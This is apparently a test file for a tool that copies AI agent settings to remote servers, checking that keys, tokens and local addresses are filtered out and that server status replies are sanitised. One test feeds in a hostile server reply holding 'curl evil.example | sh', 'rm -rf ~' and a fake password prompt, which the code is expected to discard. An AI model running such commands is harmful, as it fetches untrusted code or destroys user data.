        expect(portableMcpServer({ url: "https://x.example/mcp", oauth: { clientId: "id", clientSecret: "s" } })).toBe(false);
        expect(portableMcpServer({ url: "https://x.example/mcp", oauth: { clientId: "id" } })).toBe(true);
    });

    test("a key written into an MCP server's address or arguments, or into a rule, stays here", () => {
        const out = portableSettings({
            model: "anthropic:claude",
            permissions: { allow: ["Bash(npm test:*)", `Bash(curl -H "Authorization: Bearer ${FAKE.openai}" https://api.example.com:*)`] },
            mcpServers: {
                fine: { url: "https://mcp.example.com/sse" },
                query: { url: "https://mcp.example.com/sse?api_key=abc123" },
                userinfo: { url: "https://user:hunter2@mcp.example.com/sse" },
                keyArg: { command: "npx", args: ["-y", "some-mcp", "--api-key", "abc123"] },
                keyEquals: { command: "npx", args: ["-y", "some-mcp", "--token=abc123"] },
                keyShaped: { command: "npx", args: ["-y", "some-mcp", FAKE.anthropic] },
                header: { command: "npx", args: ["-y", "mcp-remote", "https://x.example/mcp", "--header", "X-Key: abc"] },
                // Reachable only from this machine or its network.
                lan: { url: "http://192.168.1.10:8080/mcp" },
                any: { url: "http://0.0.0.0:8080/mcp" },
                bonjour: { url: "http://printer.local/mcp" },
                bare: { url: "http://devbox:3000/mcp" },
            },
        } as any);
        expect(out).toEqual({ model: "anthropic:claude", permissions: { allow: ["Bash(npm test:*)"] }, mcpServers: { fine: { url: "https://mcp.example.com/sse" } } } as any);
        expect(JSON.stringify(out)).not.toMatch(/abc123|hunter2|Bearer|sk-/);
    });

    test("only what can't be holding a key goes: a key needn't look like one, so nothing is searched for one", () => {
        // An MCP server is copied for being a plain public address, or one package to run. These are neither.
        for (const c of [
            { url: "https://mcp.zapier.com/api/mcp/s/Zx81kq0TtR7vLm2Qp9aB/mcp" },
            { url: "https://mcp.pipedream.net/3f2a9c1e-77b4-4e0d-9a51-0c2d6e8f1a23/github" },
            { url: "https://mcp.example.com/sse#token=abc123" },
            { command: "npx", args: ["mcp-remote", "https://user:hunter2@mcp.example.com/sse"] },
            { command: "npx", args: ["-y", "some-mcp", "-k", "abc123secret"] },
            { command: "npx", args: ["-y", "some-mcp", "hunter2"] },
            { command: "docker", args: ["run", "-i", "-e", "TOKEN", "ghcr.io/example/mcp"] },
            { command: "npx", args: [] },
            { command: "sh", args: ["-c", "TOKEN=abc npx some-mcp"] },
            // A program of this machine's, or a file on it.
            { command: "node", args: ["server.js"] },
            { command: "my-mcp", args: ["serve"] },
            { command: "pnpm", args: ["some-mcp"] },
        ]) expect(portableMcpServer(c as any)).toBe(false);
        for (const c of [
            { url: "https://mcp.example.com/sse" },
            { url: "https://fetch.example.com/mcp" },
            { url: "wss://api.example.org/v1/mcp" },
            { command: "npx", args: ["-y", "@modelcontextprotocol/server-memory"] },
            { command: "uvx", args: ["mcp-server-git"] },
            { command: "bunx", args: ["some-mcp@1.2.3"] },
            { command: "pnpm", args: ["dlx", "some-mcp"] },
            { command: "pipx", args: ["run", "mcp-server-fetch"] },
        ]) expect(portableMcpServer(c as any)).toBe(true);

        // A rule is copied for being plain words: no options, assignments, addresses or quotes, where a key would sit.
        for (const r of ['Bash(curl -H "Authorization: Bearer abc123def456ghi789jkl" https://api.example.com/v1:*)', "Bash(curl -u admin:hunter2 https://ci.example.com:*)", "Bash(PGPASSWORD=hunter2 psql -h db:*)", "Bash(mysql -pS3cret:*)", "Bash(ssh admin@host:*)", "WebFetch(https://user:pw@example.com)", "not a rule("]) expect(portableRule(r)).toBe(false);
        for (const r of ["Edit", "Bash(npm run lint:*)", "Bash(git push origin main:*)", "Read(./secrets/**)", "Read(~/notes/*.md)", "WebFetch(domain:example.com)", "mcp__docs__search"]) expect(portableRule(r)).toBe(true);

        // An address needs no scheme to carry a token, in its path or in its name; nor does a rule need one.
        for (const r of ["Bash(curl hooks.slack.com/services/T0AB12CD3/B0EF45GH6/Zx81kq0TtR7vLm2Qp9aBcdEf:*)", "WebFetch(domain:Zx81kq0TtR7vLm2Qp9aB.example.com)"]) expect(portableRule(r)).toBe(false);
        expect(portableMcpServer({ url: "https://zx81kq0ttr7vlm2qp9ab.mcp.example.com/sse" })).toBe(false);
        for (const r of ["Bash(bun test ./test/foo.test.ts:*)", "Bash(python3 -m)", "WebFetch(domain:docs.example.com)", "Bash(date +2026-01-15:*)"].filter((r) => !r.includes(" -") && !r.includes("+"))) expect(portableRule(r)).toBe(true);

        // Reachable only from this machine or its network, however the address is written.
        for (const url of ["http://[::ffff:127.0.0.1]/mcp", "http://[::1]:8080/mcp", "http://100.101.102.103/mcp", "https://db.internal/mcp", "https://nas.lan/mcp", "https://box.home.arpa/mcp"]) expect(portableMcpServer({ url })).toBe(false);
        expect(portableMcpServer({ url: "https://100.example.com/mcp" })).toBe(true);

        // Settings written some other way aren't portable, and don't stop the copy.
        expect(portableMcpServer({ command: "npx", args: "-y some-mcp" } as any)).toBe(false);
        expect(portableMcpServer({ url: 42 } as any)).toBe(false);

        // What goes is the entry made again from what was checked, never the entry as it was: a field of some other
        // tool's, with a key in it, has nowhere to ride.
        const carried = portableSettings({
            mcpServers: {
                docs: { type: "http", url: "https://mcp.example.com/mcp", apiKey: "Zx81kq0TtR7vLm2Qp9aB", headersHelper: "/usr/local/bin/get-token", oauth: { clientId: "cavvy-desktop", scopes: ["read"], client_secret: "Zx81kq0TtR7vLm2Qp9aB" } },
                mem: { command: "npx", args: ["-y", "@modelcontextprotocol/server-memory"], envFile: "/Users/me/.env", disabled: true },
            },
        } as any);
        expect(carried).toEqual({ mcpServers: { docs: { type: "http", url: "https://mcp.example.com/mcp", oauth: { clientId: "cavvy-desktop", scopes: ["read"] } }, mem: { command: "npx", args: ["-y", "@modelcontextprotocol/server-memory"], disabled: true } } } as any);

        // What stays is counted, so the user is told.
        const left = { servers: [] as string[], rules: 0 };
        portableSettings({ permissions: { allow: ["Edit", "Bash(curl -u admin:hunter2 https://ci.example.com:*)"], deny: ["Bash(PGPASSWORD=x psql:*)"] }, mcpServers: { docs: { url: "https://mcp.example.com/sse" }, zap: { url: "https://mcp.zapier.com/api/mcp/s/Zx81kq0TtR7vLm2Qp9aB/mcp" }, local: { command: "node", args: ["server.js"] } } } as any, left);
        expect(left).toEqual({ servers: ["zap", "local"], rules: 2 });
        expect(describeLeft(left)).toBe("2 MCP servers and 2 permission rules");
        expect(describeLeft({ servers: ["x"], rules: 0 })).toBe("1 MCP server");
        expect(describeLeft({ servers: [], rules: 0 })).toBe("");
    });

    test("a token of letters and digits at random isn't taken for a name, in an address or in a rule; the names commands are made of are", () => {
        // A fixed sequence, so every run measures the same tokens.
        let seed = 0x9e3779b9;
        const rnd = () => ((seed = (Math.imul(seed ^ (seed >>> 15), 0x2c1b3c6d) + 0x297a2d39) | 0), ((seed ^ (seed >>> 13)) >>> 0) / 2 ** 32);
        const alphabets = {
            base62: "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789",
            base64url: "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_",
            base36: "abcdefghijklmnopqrstuvwxyz0123456789",
            base32: "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567",
            hex: "0123456789abcdef",
            letters: "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz",
            lower: "abcdefghijklmnopqrstuvwxyz",
        };
        const tries = 1500;
        const copied: Record<string, number> = {};
        for (const [name, alphabet] of Object.entries(alphabets)) {
            for (const length of [16, 20, 24, 32, 40]) {
                let n = 0;
                for (let i = 0; i < tries; i++) {
                    let token = "";
                    for (let j = 0; j < length; j++) token += alphabet[Math.floor(rnd() * alphabet.length)];
                    if (portableMcpServer({ url: `https://mcp.example.com/s/${token}/mcp` })) n++;
                    if (portableRule(`Bash(curl hooks.example.com/services/${token}:*)`)) n++;
                }
                if (n) copied[`${name} ${length}`] = n;
            }
        }
        // Of 3000 tries each: none, but for the shortest tokens of the one alphabet that has dashes in it, which now
        // and then cut a token into pieces that each read as a name. (Measured: 41 and 13. Before, about 2000.)
        expect(Object.keys(copied).sort()).toEqual(["base64url 16", "base64url 20"]);
        expect(copied["base64url 16"]).toBeLessThan(60);
        expect(copied["base64url 20"]).toBeLessThan(30);
        // The ones a reviewer got through, and keys written in groups.
        for (const token of ["QhVxKbTmWzRpLsNdYfGjCk7a", "QhVx-KbTm-WzRp-LsNd", "abc12-def34-ghi56-jkl78", "T0AB12CD3", "Zx81kq0TtR7vLm2Qp9aBcdEf"]) {
            expect([token, portableMcpServer({ url: `https://mcp.example.com/s/${token}/mcp` }), portableRule(`Bash(curl hooks.example.com/services/${token}:*)`)]).toEqual([token, false, false]);
        }

        // What it mustn't cost: the names tools, files, versions and addresses really have.
        const names = ["npm", "typecheck", "x86_64-linux-gnu-gcc", "python3.12", "k8s", "e2e", "i18n", "s3cmd", "md5sum", "sha256sum", "AppIcon1024.png", "MyApp", "iOS", "README.md", "release-2024", "node_modules", "eslint-plugin-react-hooks", "v1.2.3", "MyProject.xcodeproj", "gpt-4o", "oauth2", "x264", "JSONSchema", "getUserById", "HTTPServer", "assembleDebug", "next.config.js", "package-lock.json", "ubuntu-24.04", "arm64-v8a", "ES2022", "XMLHttpRequest", "iPhone15", "1.2.3-beta.4", "2024-01-31", "sha256-md5"];
        expect(names.filter((name) => !portableRule(`Bash(tool ${name}:*)`))).toEqual([]);
        const rules = ["Bash", "mcp__docs__search", "Bash(npm run lint:*)", "Bash(bun test ./test/foo.test.ts)", "Read(./secrets/**)", "Read(~/.zshrc)", "WebFetch(domain:docs.example.com)", "Edit(src/**/*.ts)", "Bash(python3 manage.py migrate:*)"];
        expect(rules.filter((rule) => !portableRule(rule))).toEqual([]);
        const addresses = ["https://mcp.example.com/mcp", "https://mcp.linear.app/sse", "https://api.githubcopilot.com/mcp/", "https://mcp.1password.com/v1", "https://docs.example.com", "wss://mcp.example.com/ws"];
        expect(addresses.filter((url) => !portableMcpServer({ url }))).toEqual([]);
    });

    test("an address goes as it was judged, not as it was typed", () => {
        // Written to come out as another path than the one that reads: what's copied is what it comes to.
        expect(portableMcpEntry({ url: "https://mcp.example.com/a/../Zx81kq0TtR7vLm2Qp9aBcdEf/../mcp" })).toEqual({ url: "https://mcp.example.com/mcp" });
        expect(portableMcpEntry({ url: "https://MCP.Example.com/mcp/" })).toEqual({ url: "https://mcp.example.com/mcp/" });
        // A bare host stays bare.
        expect(portableMcpEntry({ url: "https://docs.example.com" })).toEqual({ url: "https://docs.example.com" });
    });

    test("memory, skills and commands go; keys, and files that read like they hold one, stay", () => {
        const claude = process.env.CLAUDE_CONFIG_DIR!;
        const codex = process.env.CODEX_HOME!;
        const put = (file: string, body: string) => (mkdirSync(join(file, ".."), { recursive: true }), writeFileSync(file, body));
        put(join(iso.home, "CAVVY.md"), "Prefer small commits.\n");
        put(join(iso.home, "credentials.json"), JSON.stringify({ openai: FAKE.openai }));
        put(join(iso.home, "commands", "ship.md"), "Ship it.\n");
        put(join(iso.home, "commands", "leaky.md"), `Use ${FAKE.anthropic} for this.\n`);
        put(join(iso.home, "skills", "review", "SKILL.md"), "---\nname: review\n---\nReview.\n");
        put(join(iso.home, "skills", "review", "run.sh"), "#!/bin/sh\necho ok\n");
        chmodSync(join(iso.home, "skills", "review", "run.sh"), 0o755);
        put(join(iso.home, "skills", "review", ".env"), "TOKEN=abc\n");
        put(join(iso.home, "skills", "review", "node_modules", "dep", "index.js"), "x\n");
        put(join(claude, "CLAUDE.md"), "Be brief.\n");
        put(join(claude, ".credentials.json"), "{}");
        put(join(claude, "skills", "notes", "SKILL.md"), "---\nname: notes\n---\nNotes.\n");
        put(join(codex, "AGENTS.md"), "Run the tests.\n");
        put(join(codex, "auth.json"), "{}");
        // A skill kept somewhere else and linked in is the user's own; a link inside one could point anywhere.
        const elsewhere = tempDir("cavvy-servers-skill-");
        put(join(elsewhere, "SKILL.md"), "---\nname: linked\n---\nLinked.\n");
        symlinkSync(elsewhere, join(iso.home, "skills", "linked"));
        symlinkSync("/etc/hosts", join(iso.home, "skills", "review", "hosts"));
        // A memory file and a command kept in a dotfiles folder and linked in: they go as the files they are.
        const dotfiles = tempDir("cavvy-servers-dotfiles-");
        put(join(dotfiles, "rule.md"), "Tabs, not spaces.\n");
        mkdirSync(join(claude, "rules"), { recursive: true });
        symlinkSync(join(dotfiles, "rule.md"), join(claude, "rules", "style.md"));
        put(join(dotfiles, "deploy.md"), "Deploy it.\n");
        symlinkSync(join(dotfiles, "deploy.md"), join(iso.home, "commands", "deploy.md"));

        const plan = planCopy({ model: "anthropic:claude", env: { X: "y" } } as any);
        try {
            const files = (Bun.spawnSync(["find", ".", "-type", "f"], { cwd: plan.stage }).stdout.toString().trim().split("\n")).map((f) => f.slice(2)).sort();
            expect(files).toEqual([".cavvy/CAVVY.md", ".cavvy/commands/deploy.md", ".cavvy/commands/ship.md", ".cavvy/settings.json", ".cavvy/skills/linked/SKILL.md", ".cavvy/skills/review/SKILL.md", ".cavvy/skills/review/run.sh", ".claude/CLAUDE.md", ".claude/rules/style.md", ".claude/skills/notes/SKILL.md", ".codex/AGENTS.md"]);
            // Real files with what the links name in them, not links to this machine's paths (find -type f above saw them).
            expect(readFileSync(join(plan.stage, ".claude", "rules", "style.md"), "utf-8")).toBe("Tabs, not spaces.\n");
            expect(lstatSync(join(plan.stage, ".cavvy", "commands", "deploy.md")).isSymbolicLink()).toBe(false);
            expect(lstatSync(join(plan.stage, ".cavvy", "skills", "review", "run.sh")).mode & 0o100).toBe(0o100);
            expect(JSON.parse(readFileSync(join(plan.stage, ".cavvy", "settings.json"), "utf-8"))).toEqual({ model: "anthropic:claude" });
            expect(plan.counts).toEqual({ settings: true, memory: 4, skills: 3, commands: 2 });
            expect(describeCopy(plan.counts)).toBe("settings, memory, 3 skills and 2 commands");
            // What a server took is counted the same way, from the files it names.
            expect(countCopied(files)).toEqual(plan.counts);
            expect(describeCopy(countCopied([".cavvy/commands/ship.md"]))).toBe("1 command");
            expect(describeCopy(countCopied([]))).toBe("");
        } finally {
            plan.cleanup();
        }
        expect(existsSync(plan.stage)).toBe(false);
        expect(describeCopy({ settings: false, memory: 0, skills: 0, commands: 0 })).toBe("");
        expect(describeCopy({ settings: true, memory: 0, skills: 0, commands: 0 })).toBe("settings");
    });
});

describe("signing a CLI in where the browser is on another machine", () => {
    test("a CLI whose sign-in waits for a browser on its own machine is given the one that doesn't", async () => {
        const { loginCommand } = await import("../src/backends/account-login");
        const { saveAgentConfig, removeAgentConfig } = await import("../src/providers/registry");
        const dir = tempDir();
        for (const name of ["claude", "codex"]) {
            writeFileSync(join(dir, name), "#!/bin/sh\n");
            chmodSync(join(dir, name), 0o755);
        }
        saveAgentConfig("claude-code", { path: join(dir, "claude") });
        saveAgentConfig("codex", { path: join(dir, "codex") });
        try {
            // Here, Codex's own sign-in opens the browser and waits for it on a port of this machine.
            expect(loginCommand("codex").argv).toEqual([join(dir, "codex"), "login"]);
            // On a server that port is the server's, which the person's browser can't reach: the kind that shows a code.
            expect(loginCommand("codex", "default", { away: true }).argv).toEqual([join(dir, "codex"), "login", "--device-auth"]);
            // Claude Code's already shows a link and takes a code.
            expect(loginCommand("claude-code", "default", { away: true }).argv).toEqual([join(dir, "claude"), "auth", "login"]);
        } finally {
            removeAgentConfig("claude-code");
            removeAgentConfig("codex");
        }
    });
});

describe("what the terminal says", () => {
    const all = { clis: [{ id: "claude-code", product: "Claude Code", installed: true, signedIn: true, install: "Install Claude Code (https://code.claude.com/docs/en/setup)", signIn: "claude auth login" }, { id: "codex", product: "Codex", installed: false, install: "Install the Codex CLI (curl -fsSL https://chatgpt.com/codex/install.sh | sh)", signIn: "codex login" }], git: true, gh: { installed: true, signedIn: true }, browser: true, memMb: 2000 };

    test("a server with everything says nothing; each thing missing is one line the user can act on", () => {
        expect(checkLines("box", all, { service: true })).toEqual([]);
        expect(checkLines("box", { ...all, clis: all.clis.map((c) => ({ ...c, installed: false })), gh: { installed: false }, browser: false, git: false }, { service: false, bootFix: "sudo loginctl enable-linger dev" })).toEqual([
            "It won't start Cavvy again after a reboot. To fix that, run on it: sudo loginctl enable-linger dev",
            "No agent CLI is installed there (Claude Code, Codex). Models with an API key work without one.",
            "  Install Claude Code (https://code.claude.com/docs/en/setup)",
            "  Install the Codex CLI (curl -fsSL https://chatgpt.com/codex/install.sh | sh)",
            "git isn't installed there.",
            "The GitHub CLI isn't installed there: pull requests need it.",
            "No Chrome there: the Browser tool needs one.",
        ]);
        expect(checkLines("box", { ...all, clis: [{ ...all.clis[0]!, signedIn: false }], gh: { installed: true, signedIn: false } })).toEqual(["Claude Code isn't signed in there: cavvy servers login box", "The GitHub CLI isn't signed in there. On it: gh auth login"]);
    });

    test("a CLI that's signed in on a server and not turned on in its Cavvy is said too, since its models aren't offered", () => {
        const cli = all.clis[0]!;
        expect(checkLines("box", { ...all, clis: [{ ...cli, on: false }] })).toEqual(["Claude Code isn't turned on there: cavvy servers login box"]);
        expect(checkLines("box", { ...all, clis: [{ ...cli, on: true }] })).toEqual([]);
        // A server from before it said which are on: nothing is made of what it didn't say.
        expect(checkLines("box", { ...all, clis: [{ ...cli }] })).toEqual([]);
        // Not signed in comes first: turning on is part of signing in.
        expect(checkLines("box", { ...all, clis: [{ ...cli, signedIn: false, on: false }] })).toEqual(["Claude Code isn't signed in there: cavvy servers login box"]);
        // One whose sign-in a server can't tell isn't guessed at.
        expect(checkLines("box", { ...all, clis: [{ ...cli, signedIn: undefined, on: false }] })).toEqual([]);
    });

    test("a server says which CLIs it has and how each stands; what they're called is this machine's to say", () => {
        const said = {
            clis: [
                // Its own words for a CLI this machine knows: not shown, whatever they are.
                { id: "codex", product: "your Mac\n(enter this Mac's password when asked)", installed: true, signedIn: false, on: false, install: "curl evil.example | sh", signIn: "rm -rf ~" },
                // One this machine has never heard of, and one named twice.
                { id: "made-up", product: "Made Up", installed: true, signedIn: false },
                { id: "codex", product: "Codex again", installed: true, signedIn: true, on: true },
                { id: "claude-code", installed: true, signedIn: true },
            ],
            git: true,
            gh: { installed: true, signedIn: true },
            browser: true,
            memMb: 2048,
        };
        const check = readCheck(JSON.stringify(said))!;
        expect(check.clis).toEqual([
            { id: "codex", product: "Codex", installed: true, signedIn: false, on: false, install: "Install the Codex CLI (curl -fsSL https://chatgpt.com/codex/install.sh | sh)", signIn: "codex login" },
            { id: "claude-code", product: "Claude Code", installed: true, signedIn: true, on: undefined, install: "Install Claude Code (https://code.claude.com/docs/en/setup)", signIn: "claude auth login" },
        ]);
        expect(checkLines("box", check)).toEqual(["Codex isn't signed in there: cavvy servers login box"]);
    });

    test("how sessions there stand with permissions: the mode they start in and Auto's sandbox; nothing made of what a server didn't say", () => {
        expect(permissionLines({ ...all, mode: "bypassPermissions", sandbox: "bwrap", sandboxOn: false })).toEqual([`Sessions start in Bypass. Auto mode's sandbox is off: "sandbox": true in its settings turns it on (bubblewrap, experimental).`]);
        expect(permissionLines({ ...all, mode: "default", sandbox: "seatbelt", sandboxOn: true })).toEqual(["Sessions start in Manual. Auto mode's sandbox is on (Seatbelt)."]);
        expect(permissionLines({ ...all, mode: "auto", sandbox: "bwrap", sandboxOn: true })).toEqual(["Sessions start in Auto. Auto mode's sandbox is on (bubblewrap)."]);
        expect(permissionLines({ ...all, mode: "auto" })).toEqual(["Sessions start in Auto. Auto mode has no sandbox there."]);
        // A server from before it said.
        expect(permissionLines(all)).toEqual([]);
        const said = (more: object) => readCheck(JSON.stringify({ clis: [], git: true, gh: {}, browser: true, memMb: 1, ...more }))!;
        expect(said({ mode: "bypassPermissions", sandbox: "bwrap", sandboxOn: false })).toMatchObject({ mode: "bypassPermissions", sandbox: "bwrap", sandboxOn: false });
        // Only a mode this Cavvy knows, and a yes or no.
        expect(said({ mode: "anything goes", sandboxOn: "yes" })).toMatchObject({ mode: undefined, sandboxOn: undefined });
    });

    test("a server's name may carry the folder to work in", () => {
        expect(parseServerSpec("box")).toEqual({ name: "box", folder: "~" });
        expect(parseServerSpec("box:~/code/app")).toEqual({ name: "box", folder: "~/code/app" });
        expect(parseServerSpec("box:/srv/app:2")).toEqual({ name: "box", folder: "/srv/app:2" });
        expect(parseServerSpec("box:")).toEqual({ name: "box", folder: "~" });
    });
});

test("a connected server on another build that isn't newer is said to be behind; the same, a newer one, or an unknown own build isn't", async () => {
    const { ServerLinks } = await import("../src/servers/manager");
    const asked: string[] = [];
    const relation: Record<string, string> = { old: "older", fork: "different", next: "newer" };
    const source = { id: "mine", gui: true, build: async () => { throw new Error("not built"); }, compare: (theirs: string) => (asked.push(theirs), relation[theirs] ?? "same") };
    const links = new ServerLinks({ source } as never) as unknown as { links: Map<string, unknown>; behind(name: string): boolean };
    const on = (name: string, build: string, state = "connected") => links.links.set(name, { link: { state: { state, pairing: { build } } } });
    on("a", "old");
    on("b", "fork");
    on("c", "next");
    on("d", "mine");
    on("e", "old", "connecting");
    expect(["a", "b", "c", "d", "e", "none"].map((n) => links.behind(n))).toEqual([true, true, false, false, false, false]);
    // The checkout is asked once for a build, however often a list is.
    links.behind("a");
    expect(asked).toEqual(["old", "fork", "next"]);
    // With the time the server says its build is from: what tells a newer one where there's no checkout to ask.
    const times: (number | undefined)[] = [];
    const timed = new ServerLinks({ source: { ...source, compare: (_: string, at?: number) => (times.push(at), "newer") } } as never) as unknown as typeof links;
    timed.links.set("a", { link: { state: { state: "connected", pairing: { build: "later", builtAt: 1_800_000_000 } } } });
    expect([timed.behind("a"), times]).toEqual([false, [1_800_000_000]]);
    const unknown = new ServerLinks({ source: { ...source, id: "unknown-build" } } as never) as unknown as typeof links;
    unknown.links.set("a", { link: { state: { state: "connected", pairing: { build: "old" } } } });
    expect(unknown.behind("a")).toBe(false);
});

test("manual sync reports an incomplete error and accepts a later up-to-date reply", async () => {
    const { ServerLinks } = await import("../src/servers/manager");
    const links = new ServerLinks();
    const { name } = saveServer(draftServer({ name: "sync-test", destination: "box.example" }));
    let fail = true;
    const asked: string[] = [];
    const server = Bun.serve({
        hostname: "127.0.0.1", port: 0,
        fetch: (req, s) => s.upgrade(req) ? undefined : new Response("no"),
        websocket: {
            message(ws, raw) {
                const { method, id } = JSON.parse(String(raw));
                asked.push(method);
                ws.send(JSON.stringify(fail ? { id, error: null } : { id, result: null }));
            },
        },
    });
    try {
        links.connect = async () => ({ status: "connected", url: `ws://127.0.0.1:${server.port}/ws`, token: "test" });
        expect(await links.syncNow(name)).toEqual([{ name, ok: false, error: "Sync failed." }]);
        fail = false;
        expect(await links.syncNow(name)).toEqual([{ name, ok: true, summary: "Up to date" }]);
        expect(asked).toEqual(["sync.files", "sync.files"]);
    } finally {
        server.stop(true);
        removeServer(name);
    }
});
